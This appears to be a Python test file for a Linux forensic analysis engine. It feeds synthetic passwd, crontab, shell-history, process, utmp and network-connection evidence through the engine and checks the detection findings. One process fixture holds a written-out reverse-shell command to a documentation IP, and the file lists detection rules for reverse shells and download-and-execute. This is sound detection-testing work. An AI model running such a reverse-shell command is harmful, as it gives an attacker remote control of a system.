"""Linux text artifacts through API -> runner -> engine on SYNTHETIC fixtures (tests/fixtures/linuxfix.py). FIXTURE-based: real engine/runner/authorization/audit/report, synthetic bytes."""
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parent), str(Path(__file__).resolve().parents[1]), str(Path(__file__).resolve().parents[1] / "fixtures")]
import linuxfix as F  # noqa: E402
import test_engine_documents as _td  # noqa: E402
from argus_core.engine.report import verify_report  # noqa: E402


class Linux(_td.Documents):
    def test_passwd_crontab_and_history_in_one_request(self):
        ts, rep = self._go(F.PASSWD, F.CRON, F.HIST)
        self.assertEqual({i: ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(3)},
                         {0: "linux_passwd", 1: "linux_crontab", 2: "linux_shell_history"})
        self.assertEqual([ts[f"e{i}.authlog"]["state"] for i in range(3)], ["completed"] * 3)
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["cron_suspicious_command", "cron_suspicious_command", "history_anti_forensics", "history_download_and_execute", "history_privilege_or_account_change",
                                 "history_reverse_shell", "passwd_extra_uid0", "passwd_inline_hash", "passwd_odd_home", "passwd_system_shell"])
        txt = repr(rep)
        for secret in ("FIXTUREsalt", "notarealhashvalue", "SECRETKEY", "SUPERSECRET", "Hunter2pass"):
            self.assertNotIn(secret, txt)                                                       # nothing secret reaches the report
        uid0 = next(f for f in rep["findings"] if f["rule"] == "passwd_extra_uid0")
        self.assertIn("sysadm", uid0["title"])                                                 # ground truth: only 'sysadm' is a non-root UID 0
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "linux.history_command"]), 5)   # wget, reverse shell, unset, useradd, history -c

    def test_auth_log_still_flows_through_the_linux_task(self):
        line = "Mar  5 12:00:0{n} h sshd[1]: Failed password for root from 203.0.113.9 port 22 ssh2\n"
        log = "".join(line.format(n=i) for i in range(1, 7)).encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        self.assertIn("ssh_failed_burst", {f["rule"] for f in rep["findings"]})

    def test_clean_files_have_no_findings(self):
        ts, rep = self._go(b"root:x:0:0:root:/root:/bin/bash\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])

    def test_process_list_snapshot(self):
        import json

        def pr(pid, ppid, name, argv, exe, start, uid=33):
            return {"pid": pid, "ppid": ppid, "uid": uid, "name": name, "state": "S", "start_time": start, "exe": exe, "exe_error": None, "cwd": "/",
                    "cmdline": argv, "cmdline_truncated": False}
        snap = {"format": "argus.process_list/1", "host": "web1", "taken_at": "2026-12-01T10:00:00Z", "boot_time": "2026-11-30T00:00:00Z", "euid": 0,
                "truncated": False, "errors": [],
                "processes": [pr(1, 0, "systemd", ["/sbin/init"], "/usr/lib/systemd/systemd", "2026-11-30T00:00:01Z", 0),
                              pr(812, 1, "nginx", ["nginx: worker"], "/usr/sbin/nginx", "2026-11-30T00:00:05Z"),
                              pr(900, 812, "sh", ["sh", "-c", "bash -i >& /dev/tcp/198.51.100.4/443 0>&1"], "/usr/bin/dash", "2026-12-01T09:58:00Z"),
                              pr(901, 900, "kworker", ["[kworker/0:2]", "--token", "TOPSECRET1"], "/dev/shm/.k (deleted)", "2026-12-01T09:58:30Z")]}
        ts, rep = self._go(json.dumps(snap).encode())
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "process_list")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["proc_deleted_executable", "proc_kernel_thread_masquerade", "proc_shell_under_service", "proc_suspicious_cmdline",
                                 "proc_world_writable_executable"])
        sh = next(f for f in rep["findings"] if f["rule"] == "proc_shell_under_service")
        self.assertEqual(sh["basis"][0]["locator"], "pid 900")
        self.assertIn("'nginx'", sh["title"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertNotIn("TOPSECRET1", repr(rep))
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "proc.start"]), 4)

    def test_login_records_utmp(self):
        import calendar
        import time

        def t(x):
            return calendar.timegm(time.strptime(x, "%Y-%m-%dT%H:%M:%S"))
        recs = [F.utmp_record(2, t("2026-11-30T08:00:00"), line="~", user="reboot", host="6.8.0-49-generic"),
                F.utmp_record(7, t("2026-11-30T09:15:30"), pid=1234, line="pts/0", user="alice", host="203.0.113.7", ip="203.0.113.7"),
                F.utmp_record(8, t("2026-11-30T10:00:00"), pid=1234, line="pts/0"),
                F.utmp_record(7, t("2026-11-30T11:00:00"), pid=2222, line="pts/1", user="root", host="198.51.100.20", ip="198.51.100.20")]
        recs += [F.utmp_record(6, t("2026-11-30T12:00:00") + i, pid=3000 + i, line="ssh:notty", user=u, host="198.51.100.9", ip="198.51.100.9")
                 for i, u in enumerate(["admin", "admin", "oracle", "test", "root", "ubuntu"])]
        recs += [b"\0" * 384 * 2, F.utmp_record(7, t("2026-11-29T07:00:00"), pid=4444, line="pts/2", user="bob", host=":0")]
        ts, rep = self._go(b"".join(recs))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "linux_utmp")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["utmp_failed_login_burst", "utmp_root_remote_login", "utmp_time_reversal", "utmp_zeroed_records"])
        burst = next(f for f in rep["findings"] if f["rule"] == "utmp_failed_login_burst")
        self.assertTrue(burst["title"].startswith("6 failed login record(s) from 198.51.100.9"))
        self.assertEqual(burst["basis"][0]["locator"], "record 4")
        z = next(f for f in rep["findings"] if f["rule"] == "utmp_zeroed_records")
        self.assertEqual(z["basis"][0]["locator"], "record 10")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        kinds = [e["kind"] for e in rep["timeline"]]
        self.assertEqual((kinds.count("linux.boot"), kinds.count("linux.login"), kinds.count("linux.failed_login")), (1, 3, 6))

    def test_network_connections_snapshot(self):
        import json

        def c(local, lp, remote, rp, state, pid, name, exe):
            return {"proto": "tcp", "local_ip": local, "local_port": lp, "remote_ip": remote, "remote_port": rp, "state": state, "uid": 33,
                    "inode": str(lp), "process": {"pid": pid, "name": name, "exe": exe}}
        snap = {"format": "argus.network_connections/1", "host": "web1", "taken_at": "2026-12-01T10:00:00Z", "connections": [
            c("10.0.0.5", 40000, "198.51.100.4", 443, "ESTABLISHED", 900, "sh", "/usr/bin/dash"),
            c("0.0.0.0", 31337, "0.0.0.0", 0, "LISTEN", 902, "x", "/dev/shm/.x (deleted)"),
            c("0.0.0.0", 443, "0.0.0.0", 0, "LISTEN", 812, "nginx", "/usr/sbin/nginx"),
            c("10.0.0.5", 443, "203.0.113.50", 51000, "ESTABLISHED", 812, "nginx", "/usr/sbin/nginx")]}
        ts, rep = self._go(json.dumps(snap).encode())
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "network_connections")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["net_shell_external_connection", "net_suspicious_executable_socket"])
        sh = next(f for f in rep["findings"] if f["rule"] == "net_shell_external_connection")
        self.assertEqual(sh["basis"][0]["locator"], "tcp 10.0.0.5:40000 -> 198.51.100.4:443")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))


if __name__ == "__main__":
    unittest.main()
